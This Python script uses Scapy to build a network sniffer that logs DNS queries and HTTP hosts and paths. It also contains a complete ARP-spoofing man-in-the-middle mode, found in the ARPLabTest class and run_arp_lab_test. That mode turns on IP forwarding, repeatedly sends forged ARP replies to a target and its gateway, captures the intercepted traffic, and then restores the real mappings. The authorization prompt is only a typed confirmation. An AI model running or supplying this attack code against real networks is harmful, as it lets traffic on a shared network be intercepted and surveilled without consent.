#!/usr/bin/env python3
"""Network Security Sniffer: passive traffic analysis and authorized ARP lab tests.

This tool is intended for systems and networks that you own or are explicitly
authorized to assess. ARP test mode is limited to the local network segment.
It records network metadata only; it does not inspect or store credentials.
"""

from __future__ import annotations

import argparse
import ipaddress
import logging
import os
import platform
import threading
import time
from urllib.parse import urlsplit
from collections import Counter
from logging.handlers import RotatingFileHandler
from pathlib import Path
from typing import Any

import scapy.all as scapy
from scapy.layers import http

LOGGER = logging.getLogger("network_sniffer")
IP_FORWARDING_PATH = Path("/proc/sys/net/ipv4/ip_forward")
SNIFF_TIMEOUT_SECONDS = 1
ARP_REFRESH_SECONDS = 2


def decode_value(value: Any) -> str:
    """Decode packet fields safely without assuming UTF-8 input."""
    if value is None:
        return ""
    if isinstance(value, bytes):
        return value.decode("utf-8", errors="replace")
    return str(value)


def validate_ipv4(value: str, field_name: str = "IP address") -> str:
    """Return a normalized IPv4 address or raise a clear ValueError."""
    try:
        parsed = ipaddress.ip_address(value)
    except ValueError as exc:
        raise ValueError(f"Invalid {field_name}: {value!r}") from exc
    if parsed.version != 4:
        raise ValueError(f"{field_name} must be an IPv4 address")
    return str(parsed)


def get_interface(requested_interface: str | None = None) -> str:
    """Choose the requested interface or Scapy's configured default."""
    available = scapy.get_if_list()
    if requested_interface:
        if requested_interface not in available:
            raise ValueError(
                f"Interface {requested_interface!r} was not found. "
                f"Available interfaces: {', '.join(available) or 'none'}"
            )
        return requested_interface

    interface = str(scapy.conf.iface)
    if not interface:
        raise RuntimeError("Scapy could not determine a network interface")
    return interface


def get_gateway_ip() -> str:
    """Detect the IPv4 default gateway and return a consistent string value."""
    try:
        route = scapy.conf.route.route("0.0.0.0")
        gateway = route[2]
    except (AttributeError, IndexError, TypeError, OSError) as exc:
        raise RuntimeError("Could not determine the default gateway") from exc

    if not gateway or gateway == "0.0.0.0":
        raise RuntimeError("No IPv4 default gateway was found")
    return validate_ipv4(str(gateway), "gateway address")


def read_ip_forwarding() -> str:
    """Read and preserve the current Linux IPv4 forwarding setting."""
    if platform.system() != "Linux" or not IP_FORWARDING_PATH.exists():
        raise RuntimeError("ARP test mode requires Linux IPv4 forwarding support")
    try:
        value = IP_FORWARDING_PATH.read_text(encoding="ascii").strip()
    except OSError as exc:
        raise RuntimeError("Could not read the current IP forwarding setting") from exc
    if value not in {"0", "1"}:
        raise RuntimeError(f"Unexpected IP forwarding value: {value!r}")
    return value


def write_ip_forwarding(value: str) -> None:
    """Set Linux IPv4 forwarding to the previously-read or requested value."""
    if value not in {"0", "1"}:
        raise ValueError("IP forwarding must be '0' or '1'")
    try:
        IP_FORWARDING_PATH.write_text(value, encoding="ascii")
    except OSError as exc:
        raise RuntimeError(
            "Could not change IP forwarding. Run with the required system permissions."
        ) from exc


class TrafficAnalyzer:
    """Collect protocol and request metadata without reading application bodies."""

    def __init__(self) -> None:
        self.packet_counts: Counter[str] = Counter()
        self.dns_queries: Counter[str] = Counter()
        self.http_hosts: Counter[str] = Counter()
        self._lock = threading.Lock()

    def process_packet(self, packet: Any) -> None:
        """Handle one packet; malformed or unexpected packets are safely skipped."""
        try:
            if packet.haslayer(scapy.DNSQR):
                query = decode_value(packet[scapy.DNSQR].qname).rstrip(".").strip()
                if query:
                    with self._lock:
                        self.packet_counts["DNS"] += 1
                        self.dns_queries[query] += 1
                    LOGGER.info("[DNS] %s", query)
                return

            if packet.haslayer(http.HTTPRequest):
                request = packet[http.HTTPRequest]
                host = decode_value(getattr(request, "Host", b"")).strip()
                path = urlsplit(decode_value(getattr(request, "Path", b"/")).strip()).path or "/"
                if host:
                    with self._lock:
                        self.packet_counts["HTTP"] += 1
                        self.http_hosts[host] += 1
                    LOGGER.info("[HTTP metadata] %s%s", host, path or "/")
                return

            if packet.haslayer(scapy.ARP):
                protocol = "ARP"
            elif packet.haslayer(scapy.TCP):
                protocol = "TCP"
            elif packet.haslayer(scapy.UDP):
                protocol = "UDP"
            elif packet.haslayer(scapy.IP):
                protocol = "IP"
            else:
                protocol = "OTHER"

            with self._lock:
                self.packet_counts[protocol] += 1
        except (AttributeError, IndexError, TypeError, UnicodeError, ValueError) as exc:
            LOGGER.debug("Skipped an unreadable packet: %s", exc)

    def snapshot(self) -> dict[str, Any]:
        """Return a thread-safe copy of the current statistics."""
        with self._lock:
            return {
                "packets": dict(self.packet_counts),
                "dns_queries": self.dns_queries.most_common(10),
                "http_hosts": self.http_hosts.most_common(10),
            }

    def log_summary(self) -> None:
        stats = self.snapshot()
        total = sum(stats["packets"].values())
        LOGGER.info("--- Session summary ---")
        LOGGER.info("Packets by protocol: %s", stats["packets"] or "none")
        LOGGER.info("Total analyzed packets: %s", total)
        if stats["dns_queries"]:
            LOGGER.info("Top DNS queries: %s", stats["dns_queries"])
        if stats["http_hosts"]:
            LOGGER.info("Top HTTP hosts: %s", stats["http_hosts"])


class ARPLabTest:
    """Perform ARP resolution testing on an explicitly authorized local lab."""

    def __init__(self, target_ip: str, gateway_ip: str, interface: str) -> None:
        self.target_ip = validate_ipv4(target_ip, "target address")
        self.gateway_ip = validate_ipv4(gateway_ip, "gateway address")
        self.interface = interface
        if self.target_ip == self.gateway_ip:
            raise ValueError("Target and gateway IP addresses must be different")

        self.target_mac = scapy.getmacbyip(self.target_ip)
        self.gateway_mac = scapy.getmacbyip(self.gateway_ip)
        self.attacker_mac = scapy.get_if_hwaddr(self.interface)
        if not self.target_mac:
            raise RuntimeError(f"Could not resolve the target MAC address for {self.target_ip}")
        if not self.gateway_mac:
            raise RuntimeError(f"Could not resolve the gateway MAC address for {self.gateway_ip}")

    def _send_arp_mapping(
        self,
        victim_ip: str,
        victim_mac: str,
        claimed_ip: str,
        claimed_mac: str,
        count: int = 1,
    ) -> None:
        packet = (
            scapy.Ether(dst=victim_mac)
            / scapy.ARP(
                op=2,
                pdst=victim_ip,
                hwdst=victim_mac,
                psrc=claimed_ip,
                hwsrc=claimed_mac,
            )
        )
        scapy.sendp(packet, iface=self.interface, count=count, verbose=False)

    def poison_once(self) -> None:
        """Send the two ARP test announcements used in the lab MITM exercise."""
        self._send_arp_mapping(
            self.target_ip, self.target_mac, self.gateway_ip, self.attacker_mac
        )
        self._send_arp_mapping(
            self.gateway_ip, self.gateway_mac, self.target_ip, self.attacker_mac
        )

    def restore(self) -> None:
        """Re-announce both genuine mappings, attempting each even if one fails."""
        errors: list[Exception] = []
        mappings = (
            (self.target_ip, self.target_mac, self.gateway_ip, self.gateway_mac),
            (self.gateway_ip, self.gateway_mac, self.target_ip, self.target_mac),
        )
        for victim_ip, victim_mac, peer_ip, peer_mac in mappings:
            try:
                self._send_arp_mapping(victim_ip, victim_mac, peer_ip, peer_mac, count=4)
            except Exception as exc:  # Cleanup must still attempt the second mapping.
                errors.append(exc)
        if errors:
            raise RuntimeError(
                "One or more ARP restoration announcements failed: "
                + "; ".join(str(error) for error in errors)
            )


def capture_worker(interface: str, analyzer: TrafficAnalyzer, stop_event: threading.Event) -> None:
    """Capture packets in short intervals so shutdown can be handled promptly."""
    while not stop_event.is_set():
        try:
            scapy.sniff(
                iface=interface,
                store=False,
                prn=analyzer.process_packet,
                timeout=SNIFF_TIMEOUT_SECONDS,
            )
        except Exception:
            LOGGER.exception("Packet capture stopped because Scapy reported an error")
            stop_event.set()
            return


def start_capture_thread(
    interface: str, analyzer: TrafficAnalyzer, stop_event: threading.Event
) -> threading.Thread:
    thread = threading.Thread(
        target=capture_worker,
        args=(interface, analyzer, stop_event),
        name="network-sniffer-capture",
        daemon=True,
    )
    thread.start()
    return thread


def confirm_authorized_lab() -> None:
    """Require an explicit local confirmation before ARP lab mode starts."""
    print(
        "\nARP lab mode changes ARP tables on the selected local network. "
        "Use it only in a lab you own or are explicitly authorized to test."
    )
    confirmation = input("Type AUTHORIZED to continue: ").strip()
    if confirmation != "AUTHORIZED":
        raise RuntimeError("Authorization confirmation not provided; nothing was started")


def run_passive(interface: str, duration: float | None) -> None:
    analyzer = TrafficAnalyzer()
    stop_event = threading.Event()
    thread = start_capture_thread(interface, analyzer, stop_event)
    LOGGER.info("Passive monitoring started on %s. Press Ctrl+C to stop.", interface)
    try:
        if duration is None:
            while not stop_event.wait(0.5):
                pass
        else:
            stop_event.wait(duration)
    except KeyboardInterrupt:
        LOGGER.info("Stopping passive monitoring...")
    finally:
        stop_event.set()
        thread.join(timeout=3)
        analyzer.log_summary()


def run_arp_lab_test(
    interface: str,
    target_ip: str,
    gateway_ip: str,
    duration: float | None,
) -> None:
    tester = ARPLabTest(target_ip, gateway_ip, interface)
    previous_forwarding = read_ip_forwarding()
    analyzer = TrafficAnalyzer()
    stop_event = threading.Event()
    capture_thread: threading.Thread | None = None
    forwarding_changed = False

    try:
        write_ip_forwarding("1")
        forwarding_changed = True
        capture_thread = start_capture_thread(interface, analyzer, stop_event)
        LOGGER.warning(
            "Authorized ARP lab test started: target=%s gateway=%s interface=%s",
            tester.target_ip,
            tester.gateway_ip,
            interface,
        )
        started_at = time.monotonic()
        while not stop_event.is_set():
            tester.poison_once()
            if duration is not None and time.monotonic() - started_at >= duration:
                break
            stop_event.wait(ARP_REFRESH_SECONDS)
    except KeyboardInterrupt:
        LOGGER.info("Stopping ARP lab test...")
    finally:
        stop_event.set()
        if capture_thread is not None:
            capture_thread.join(timeout=3)
        try:
            tester.restore()
            LOGGER.info("Original ARP mappings were re-announced to both lab devices")
        except Exception:
            LOGGER.exception("ARP restoration encountered an error; check the lab devices")
        if forwarding_changed:
            try:
                write_ip_forwarding(previous_forwarding)
                LOGGER.info("IPv4 forwarding restored to its previous value (%s)", previous_forwarding)
            except Exception:
                LOGGER.exception("Could not restore the original IPv4 forwarding setting")
        analyzer.log_summary()


def configure_logging(log_file: str | None, verbose: bool) -> None:
    handlers: list[logging.Handler] = [logging.StreamHandler()]
    if log_file:
        handlers.append(
            RotatingFileHandler(log_file, maxBytes=1_000_000, backupCount=3, encoding="utf-8")
        )
    logging.basicConfig(
        level=logging.DEBUG if verbose else logging.INFO,
        format="%(asctime)s | %(levelname)s | %(message)s",
        handlers=handlers,
        force=True,
    )


def build_argument_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        description="Passive network metadata monitoring and authorized ARP lab testing."
    )
    parser.add_argument("--interface", help="Network interface (default: Scapy's active interface)")
    parser.add_argument("--arp-test", action="store_true", help="Enable ARP lab test mode")
    parser.add_argument("--target", help="Target IPv4 address (required with --arp-test)")
    parser.add_argument("--gateway", help="Gateway IPv4 address (default: auto-detected)")
    parser.add_argument("--duration", type=float, help="Stop after this many seconds")
    parser.add_argument("--log-file", help="Optional rotating log file path")
    parser.add_argument("--verbose", action="store_true", help="Enable debug logging")
    return parser


def main(argv: list[str] | None = None) -> int:
    parser = build_argument_parser()
    args = parser.parse_args(argv)

    if args.duration is not None and args.duration <= 0:
        parser.error("--duration must be greater than zero")
    if args.arp_test and not args.target:
        parser.error("--target is required when using --arp-test")
    if not args.arp_test and (args.target or args.gateway):
        parser.error("--target and --gateway can only be used with --arp-test")

    try:
        configure_logging(args.log_file, args.verbose)
        interface = get_interface(args.interface)
        LOGGER.info("Interface: %s", interface)

        if not args.arp_test:
            LOGGER.info("Mode: passive metadata monitoring (no ARP changes)")
            run_passive(interface, args.duration)
            return 0

        if platform.system() != "Linux":
            raise RuntimeError("ARP lab test mode currently requires Linux")
        if hasattr(os, "geteuid") and os.geteuid() != 0:
            raise RuntimeError("ARP lab test mode requires elevated permissions (for example, sudo)")

        target_ip = validate_ipv4(args.target, "target address")
        gateway_ip = validate_ipv4(args.gateway, "gateway address") if args.gateway else get_gateway_ip()
        confirm_authorized_lab()
        run_arp_lab_test(interface, target_ip, gateway_ip, args.duration)
        return 0
    except (RuntimeError, ValueError, OSError) as exc:
        LOGGER.error("%s", exc)
        return 1
    except Exception:
        LOGGER.exception("Unexpected error; cleanup was attempted where applicable")
        return 1


if __name__ == "__main__":
    raise SystemExit(main())
